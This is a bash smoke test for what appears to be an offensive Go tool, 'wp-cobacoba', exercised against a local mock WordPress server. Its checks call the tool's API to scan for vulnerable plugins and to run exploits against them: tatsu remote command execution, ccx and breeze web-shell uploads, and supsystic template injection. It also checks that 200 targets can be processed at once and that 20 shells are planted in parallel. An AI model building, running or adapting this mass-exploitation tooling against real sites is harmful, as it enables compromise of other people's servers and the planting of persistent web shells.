#!/usr/bin/env bash
# End-to-end smoke test for the Go engine against the local mock WP.
#   bash tests/smoke_go.sh
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/.." && pwd)"
API=http://127.0.0.1:8787
MOCK=http://127.0.0.1:8899
BIN="$ROOT/bin/wp-cobacoba"

cleanup() {
  [ -n "${GO_PID:-}" ] && kill "$GO_PID" 2>/dev/null
  [ -n "${MOCK_PID:-}" ] && kill "$MOCK_PID" 2>/dev/null
}
trap cleanup EXIT

[ -x "$BIN" ] || { echo "build first: cd engine && go build -o ../bin/wp-cobacoba ."; exit 1; }
if ! command -v php >/dev/null 2>&1; then
  echo "skip: needs php for the test bed (pkg install php / apt install php-cli)"
  exit 0
fi
fuser -k -n tcp 8899 >/dev/null 2>&1
php -S 127.0.0.1:8899 -t "$HERE/php" "$HERE/php/router.php" >/tmp/mockwp.log 2>&1 &
MOCK_PID=$!
"$BIN" -mode serve -port 8787 -static "$ROOT" >/tmp/gosrv.log 2>&1 &
GO_PID=$!
sleep 2.5

pass=0; fail=0
check() {
  if printf '%s' "$3" | grep -q "$2"; then echo "  ok   $1"; pass=$((pass+1));
  else echo "  FAIL $1 (wanted '$2', got: $(printf '%s' "$3" | head -c 180))"; fail=$((fail+1)); fi
}

echo "[static]"
for f in / /app.js /styles.css; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$API$f")
  check "GET $f" "200" "$code"
done

echo "[health]"
check health '"status":"ok"' "$(curl -s $API/api/health)"

echo "[scan-vuln]"
r=$(curl -s -X POST $API/api/scan-vuln -H 'Content-Type: application/json' -d "{\"target\":\"$MOCK/wp-login.php\"}")
for k in tatsu wp_automatic ccx contact_form_supsystic; do check "detect $k" "\"$k\"" "$r"; done

echo "[check + cve]"
r=$(curl -s -X POST $API/api/check -H 'Content-Type: application/json' -d "{\"target\":\"$MOCK/wp-login.php\",\"timeout\":6}")
check "cve_vulnerable" '"status":"cve_vulnerable"' "$r"
check "version 3.3.11" '3.3.11' "$r"

echo "[exploit tatsu]"
r=$(curl -s -X POST $API/api/exploit -H 'Content-Type: application/json' -d "{\"target\":\"$MOCK/wp-login.php\",\"exploit_type\":\"tatsu\",\"cmd\":\"id\"}")
check "shell_url" '"shell_url"' "$r"
check "rce output" 'uid=\|\[y2k\]' "$r"

echo "[exploit ccx]"
r=$(curl -s -X POST $API/api/exploit -H 'Content-Type: application/json' -d "{\"target\":\"$MOCK/wp-login.php\",\"exploit_type\":\"ccx\"}")
check "shell uploaded" '"shell_uploaded":true' "$r"

echo "[exploit supsystic]"
r=$(curl -s -X POST $API/api/exploit -H 'Content-Type: application/json' -d "{\"target\":\"$MOCK/wp-login.php\",\"exploit_type\":\"contact_form_supsystic\",\"page\":\"$MOCK/contact/\",\"cmd\":\"id\"}")
check "ssti output" 'uid=\|MOCK_EXEC' "$r"
check "version 1.7.36" '1.7.36' "$r"

echo "[exploit breeze - graceful]"
r=$(curl -s -X POST $API/api/exploit -H 'Content-Type: application/json' -d "{\"target\":\"$MOCK/wp-login.php\",\"exploit_type\":\"breeze\",\"payload\":\"$MOCK/x.php\"}")
check "breeze sideload" 'payload cached\|shell_url' "$r"

echo "[batch 200]"
python3 -c "open('/tmp/_t200.txt','w').write('\n'.join(['$MOCK/wp-login.php']*200))"
r=$(curl -s -X POST $API/api/check-batch -H 'Content-Type: application/json' -d "{\"targets\":$(python3 -c "import json;print(json.dumps(['$MOCK/wp-login.php']*200))"),\"timeout\":6,\"concurrency\":200}")
check "count 200" '"count":200' "$r"

echo "[exploit-parallel]"
r=$(curl -s -X POST $API/api/exploit-parallel -H 'Content-Type: application/json' -d "{\"targets\":$(python3 -c "import json;print(json.dumps(['$MOCK/wp-login.php']*20))"),\"exploit_type\":\"tatsu\",\"concurrency\":20}")
check "20 shells" '"success":20' "$r"

echo
echo "pass=$pass fail=$fail"
[ "$fail" -eq 0 ]
